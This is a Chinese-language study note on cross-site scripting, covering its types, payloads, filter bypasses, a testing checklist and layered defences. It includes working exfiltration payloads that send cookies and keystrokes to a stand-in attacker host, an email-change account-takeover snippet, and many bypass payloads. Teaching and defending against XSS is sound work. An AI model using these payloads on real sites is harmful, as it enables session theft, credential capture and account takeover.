---
title: "XSS：从弹一个窗到接管账号"
description: "反射、存储、DOM 三类的区别，常用 payload、上下文绕过手法与 CSP 防御，附可复用的验证清单"
author: 薛易灿
date: 2026-04-02
tags: [xss, web, 前端安全, csp]
category: Web
type: note
draft: false
difficulty: medium
featured: true
status: published
---

## 本质：让别人的浏览器执行你的 JS

XSS 不是「弹窗漏洞」。`alert(1)` 只是证明代码被执行了，真正的价值在于**你的 JS 和目标用户的 JS 跑在同一个源里**——能读 cookie、能读 DOM、能带着受害者的会话发请求。

所以 XSS 的定级从来不看能不能弹窗，而看这条链能接到哪里：

```text
注入点 → 执行 → 读取凭据 / 以受害者身份操作 → 横向移动
```

## 一、三种类型

| 类型 | 载荷落在哪 | 触发方式 | 典型入口 |
|------|-----------|----------|----------|
| 反射型 | URL 参数回显到页面 | 诱导点击链接 | 搜索框、错误页 |
| 存储型 | 数据库，每次访问都渲染 | 任何人打开页面 | 评论、昵称、工单 |
| DOM 型 | 完全在前端，服务端看不到 | 前端 JS 自己拼接 | `location.hash`、`innerHTML` |

存储型危害最大——一次注入，所有访问者中招。DOM 型最容易被漏掉，因为**抓包看不到 payload**，它根本没到服务端。

```javascript
// DOM 型的经典写法：hash 直接进 innerHTML
document.getElementById("output").innerHTML = location.hash.slice(1);
```

## 二、能干什么：三类实战 payload

### 1. 窃取 Cookie

```html
<script>
fetch('https://hacker.thm/steal?cookie=' + btoa(document.cookie));
</script>
```

`btoa()` 做 base64，避免 cookie 里的特殊字符破坏 URL。前提是 cookie 没有 `HttpOnly`——这也是 `HttpOnly` 存在的唯一理由。

### 2. 键盘记录

```html
<script>
document.onkeypress = function(e) {
  fetch('https://hacker.thm/log?key=' + btoa(e.key));
};
</script>
```

在登录页注入这段，受害者输入的账号密码会逐字符发出去。比偷 cookie 更直接，因为它绕过了 `HttpOnly`。

### 3. 以受害者身份调用业务接口

这是最被低估的一类。不偷凭据，直接用当前会话干坏事：

```html
<script>
user.changeEmail('attacker@hacker.thm');
</script>
```

改绑邮箱之后走「忘记密码」，验证码就发到攻击者邮箱了——**一次 XSS 变成账号接管**。

同类思路还有：`fetch('/api/transfer', {method:'POST', body:'...'})`、自动关注、自动发帖。

## 三、绕过：过滤永远只做了一次

### 大小写与嵌套

```html
</sCrIpT>
<scr<script>ipt>alert(1)</scr</script>ipt>
```

### 编码

```text
<script>alert(1);<%2FsCrIpT>      <!-- 斜杠编码 -->
&lt;script&gt;alert(1)&lt;/script&gt;   <!-- 实体编码，看上下文是否二次解码 -->
```

### 换标签：`<script>` 被封就换事件

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<a href="javascript:alert(1)">click</a>
```

`<img src=x onerror=...>` 是最通用的一个：`src` 加载失败必然触发 `onerror`，不依赖用户交互。

### 上下文决定 payload

同样的输入，落在不同位置需要不同的闭合方式：

| 落点 | 示例 | 构造思路 |
|------|------|----------|
| HTML 标签之间 | `<div>INPUT</div>` | 直接 `<script>` 或 `<img onerror>` |
| 属性值内（双引号） | `<input value="INPUT">` | `"><script>alert(1)</script>` |
| 属性值内（单引号） | `<input value='INPUT'>` | `'><script>alert(1)</script>` |
| `href` / `src` 内 | `<a href="INPUT">` | `javascript:alert(1)` |
| `<script>` 块内 | `var a = "INPUT";` | `";alert(1);//` |

**先确定上下文，再写 payload**，比背一百个绕过字典有效。

## 四、验证清单

拿到一个疑似注入点，按这个顺序试，命中即停：

1. 原样回显？`<b>test</b>` 看是否被转义
2. 事件型：`"><img src=x onerror=alert(1)>`
3. 属性型：`" onmouseover="alert(1)`
4. URL 型：`javascript:alert(1)`（注意部分浏览器对 `javascript:` 有额外限制）
5. 若长度受限，用短 payload：`<svg/onload=alert(1)>`
6. 若被 CSP 拦，看 `script-src` 是否有 `unsafe-inline`、是否有可用的 JSONP 端点

## 五、防御：四层，缺一层都可能被打穿

### 1. 输出编码（最重要）

按上下文编码，不是「过滤输入」。同一份数据在 HTML、属性、JS、URL 里需要不同的编码方式。用成熟模板引擎的自动转义，别自己写 `str_replace`。

### 2. 输入校验

白名单优于黑名单。`<script>` 黑名单永远漏，因为标签和事件有几百种组合。

### 3. Cookie 加固

```text
Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax
```

`HttpOnly` 挡住窃取 cookie，`SameSite` 挡住跨站请求携带。这两个不能防 XSS 本身，但能砍掉最值钱的那条链。

### 4. CSP

```text
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'
```

CSP 是最后一道网。注意 `script-src` 里出现 `'unsafe-inline'` 基本等于没开；只写域名而不写 nonce/hash 时，JSONP 端点会成为绕过入口。

## 小结

XSS 的防御没有银弹，是**编码 + 校验 + HttpOnly + CSP** 的叠加。反过来，攻击时也别只盯着 `alert`——先想清楚这条链的终点是 cookie、是 CSRF 式的业务操作，还是账号接管，payload 自然就写出来了。
